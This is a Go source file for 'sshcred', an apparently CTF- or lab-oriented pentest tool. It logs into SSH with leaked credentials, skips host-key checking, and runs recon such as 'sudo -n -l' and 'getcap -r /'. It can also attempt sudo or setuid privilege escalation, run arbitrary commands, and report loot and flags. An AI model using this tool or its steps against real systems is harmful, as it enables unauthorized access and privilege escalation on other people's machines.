package main

import (
	"fmt"
	"net"
	"os"
	"strconv"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

const version = "1.0"

type options struct {
	host    string
	port    int
	user    string
	senha   string
	keyFile string
	cmd     string
	recon   bool
	escalar bool
	timeout time.Duration
	json    bool
}

func usage() {
	fmt.Fprintf(os.Stderr, `sshcred %s — login SSH com credencial já conhecida e leitura do que ela abre

USO
  sshcred <host> -u <usuário> -pw <senha> [opções]
  sshcred <host> -u <usuário> -key <arquivo> [opções]

CONEXÃO
  -u, -user <nome>    usuário                                        (obrigatório)
  -pw, -senha <s>     senha em texto puro           (exclusivo com -key)
  -key <arquivo>      chave privada                 (exclusivo com -pw)
  -port <n>           porta do SSH                                   (padrão: 22)
  -timeout <s>        timeout de conexão e de cada comando           (padrão: 15)

O QUE FAZER DEPOIS DO LOGIN
  -recon              leitura de reconhecimento: id, hostname, uname, home,
                      user.txt, sudo -n -l e getcap -r /             (padrão: ligado)
  -no-recon           só autentica e sai (útil para validar a credencial)
  -escalar            TENTA escalar sobre o que o recon achou: sudo sem senha e
                      capability de setuid. Cada tentativa é verificada com
                      "id -u" NO ALVO — só uid 0 conta como root. Não roda
                      exploit de kernel nem escreve arquivo de sistema.
  -c, -cmd <comando>  executa um comando extra e devolve a saída

SAÍDA
  -json               NDJSON em stdout (begin/cred/session/finding/log/end).
                      A senha NÃO vai no argv do evento begin.

LIMITE QUE A FERRAMENTA SE IMPÕE
  Uma tentativa de autenticação por execução, com um método só. Não existe flag
  de wordlist, de lista de usuários ou de repetição: descobrir credencial é
  trabalho de outra etapa, e brute force de SSH continua fora do repertório.

EXEMPLOS
  # credencial vazada num dump de aplicação (o caso da Lab-A)
  sshcred 172.20.7.215 -u rhbackup -pw 'Bkp@Server#2024'

  # só validar que o par autentica, sem ler nada do alvo
  sshcred alvo-a.lab -u rhbackup -pw 'Bkp@Server#2024' -no-recon

  # um comando específico, com eventos para o motor
  sshcred alvo-a.lab -u rhbackup -pw '...' -c 'cat /etc/crontab' -json
`, version)
}

func die(format string, a ...any) {
	msg := fmt.Sprintf(format, a...)
	finish(false, msg)
	fmt.Fprintf(os.Stderr, "sshcred: %s\n", msg)
	fmt.Fprintln(os.Stderr, `tente "sshcred -h"`)
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{port: 22, timeout: 15 * time.Second, recon: true}
	i := 0
	next := func(name string) string {
		if i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		i++
		return argv[i]
	}
	for ; i < len(argv); i++ {
		a := argv[i]
		switch a {
		case "-h", "-help", "--help":
			usage()
			os.Exit(0)
		case "-u", "-user":
			o.user = next(a)
		case "-pw", "-senha", "-password":
			o.senha = next(a)
		case "-key", "-i":
			o.keyFile = next(a)
		case "-port", "-P":
			n, err := strconv.Atoi(next(a))
			if err != nil || n <= 0 || n > 65535 {
				die("porta inválida")
			}
			o.port = n
		case "-c", "-cmd":
			o.cmd = next(a)
		case "-recon":
			o.recon = true
		case "-escalar":
			o.escalar = true
		case "-no-recon":
			o.recon = false
		case "-timeout":
			v := next(a)
			if d, err := time.ParseDuration(v); err == nil {
				o.timeout = d
			} else if n, err := strconv.Atoi(v); err == nil {
				o.timeout = time.Duration(n) * time.Second
			} else {
				die("timeout inválido: %q", v)
			}
		case "-json":
			o.json = true
		default:
			if strings.HasPrefix(a, "-") {
				die("opção desconhecida: %s", a)
			}
			if o.host != "" {
				die("mais de um host informado (%s e %s) — uma execução, um alvo", o.host, a)
			}
			o.host = a
		}
	}
	return o
}

func (o *options) validar() {
	if o.host == "" {
		die("informe o host")
	}
	if o.user == "" {
		die("informe o usuário com -u")
	}
	if o.senha == "" && o.keyFile == "" {
		die("informe a senha (-pw) ou a chave (-key): esta ferramenta não descobre credencial, ela usa a que você já tem")
	}
	if o.senha != "" && o.keyFile != "" {
		die("-pw e -key são exclusivos: uma tentativa por execução, com um método só")
	}
}

func main() {
	o := parseArgs(os.Args[1:])
	jsonOut = o.json
	emitBegin(sanitizeArgv(os.Args[1:]))
	o.validar()

	addr := net.JoinHostPort(o.host, strconv.Itoa(o.port))
	tipo := "password"
	var auths []ssh.AuthMethod
	var auth ssh.AuthMethod
	if o.keyFile != "" {
		b, err := os.ReadFile(o.keyFile)
		if err != nil {
			die("não consegui ler a chave %s: %v", o.keyFile, err)
		}
		signer, err := ssh.ParsePrivateKey(b)
		if err != nil {
			die("chave privada inválida ou protegida por passphrase: %v", err)
		}
		auth, tipo = ssh.PublicKeys(signer), "key"
		auths = []ssh.AuthMethod{auth}
	} else {
		auth = ssh.Password(o.senha)
		kbd := ssh.KeyboardInteractive(func(_, _ string, questions []string, _ []bool) ([]string, error) {
			resp := make([]string, len(questions))
			for i := range questions {
				resp[i] = o.senha
			}
			return resp, nil
		})
		auths = []ssh.AuthMethod{auth, kbd}
	}

	fingerprint := ""
	cfg := &ssh.ClientConfig{
		User:    o.user,
		Auth:    auths,
		Timeout: o.timeout,
		HostKeyCallback: func(_ string, _ net.Addr, key ssh.PublicKey) error {
			fingerprint = ssh.FingerprintSHA256(key)
			return nil
		},
	}

	cli, err := ssh.Dial("tcp", addr, cfg)
	if err != nil {
		msg := fmt.Sprintf("%s@%s não autenticou: %v", o.user, addr, err)
		if !jsonOut {
			fmt.Fprintln(os.Stderr, "sshcred: "+msg)
		}
		emitLog("warn", msg)
		finish(false, msg)
		os.Exit(1)
	}
	defer cli.Close()

	if fingerprint != "" {
		emitLog("info", "host key "+fingerprint)
	}
	if !jsonOut {
		fmt.Printf("[+] %s@%s autenticou (%s)\n", o.user, addr, tipo)
		if fingerprint != "" {
			fmt.Printf("    host key: %s\n", fingerprint)
		}
	}

	r := novoRecon(cli, o.timeout)
	info := r.identidade()

	emit("cred", ev{
		"user": o.user, "secret": segredoDoEvento(o), "type": tipo,
		"service": "ssh", "target": o.host, "valid": true,
		"admin": info.uid == 0,
	})
	emit("session", ev{
		"id":     "sshcred-" + o.user + "@" + o.host,
		"remote": addr,
	})
	detalhe := fmt.Sprintf("login aceito como %s (uid=%d)", o.user, info.uid)
	if info.uname != "" {
		detalhe += " — " + info.uname
	}
	emit("finding", ev{
		"ftype": "ssh-acesso", "sev": "crit",
		"title":  "acesso SSH válido: " + o.user + "@" + o.host,
		"detail": detalhe + ". A credencial veio de vazamento, não de adivinhação; o alvo a aceitou.",
		"host":   o.host, "port": o.port,
		"cmds": []string{"ssh " + o.user + "@" + o.host},
		"alvo": o.user,
	})
	if !jsonOut {
		fmt.Printf("[+] %s\n", detalhe)
	}

	achados := 0
	if o.recon {
		achados = r.rodar(o)
	}
	if o.escalar {
		if !o.recon {
			r.rodar(o)
		}
		r.escalar(o, info)
	}
	if o.cmd != "" {
		saida := r.exec(o.cmd)
		if !jsonOut {
			fmt.Printf("\n$ %s\n%s\n", o.cmd, saida)
		}
		emit("loot", ev{
			"key": "cmd:" + o.cmd, "preview": clip(saida, 4000), "bytes": len(saida),
		})
		for _, f := range flagsEm(saida) {
			emitFlag(f, o.cmd)
			achados++
		}
	}
	if !jsonOut {
		fmt.Printf("\n[i] %d achado(s) de escalada na leitura inicial — o privesc aprofunda\n", achados)
	}
	finish(true, "")
}

func segredoDoEvento(o *options) string {
	if o.keyFile != "" {
		return o.keyFile
	}
	return o.senha
}

// sanitizeArgv mascara o valor que segue -pw/-senha/-password: a senha NAO vai no argv
// do evento begin, como promete a ajuda.
func sanitizeArgv(argv []string) []string {
	out := make([]string, len(argv))
	copy(out, argv)
	for i := 0; i+1 < len(out); i++ {
		switch out[i] {
		case "-pw", "-senha", "-password":
			out[i+1] = "***"
		}
	}
	return out
}

func emitFlag(flag, onde string) {
	emit("finding", ev{
		"ftype": "flag", "sev": "crit",
		"title":  "flag encontrada via SSH",
		"detail": flag + " (em " + onde + ")",
		"alvo":   flag,
	})
	if !jsonOut {
		fmt.Printf("[!] FLAG: %s (%s)\n", flag, onde)
	}
}
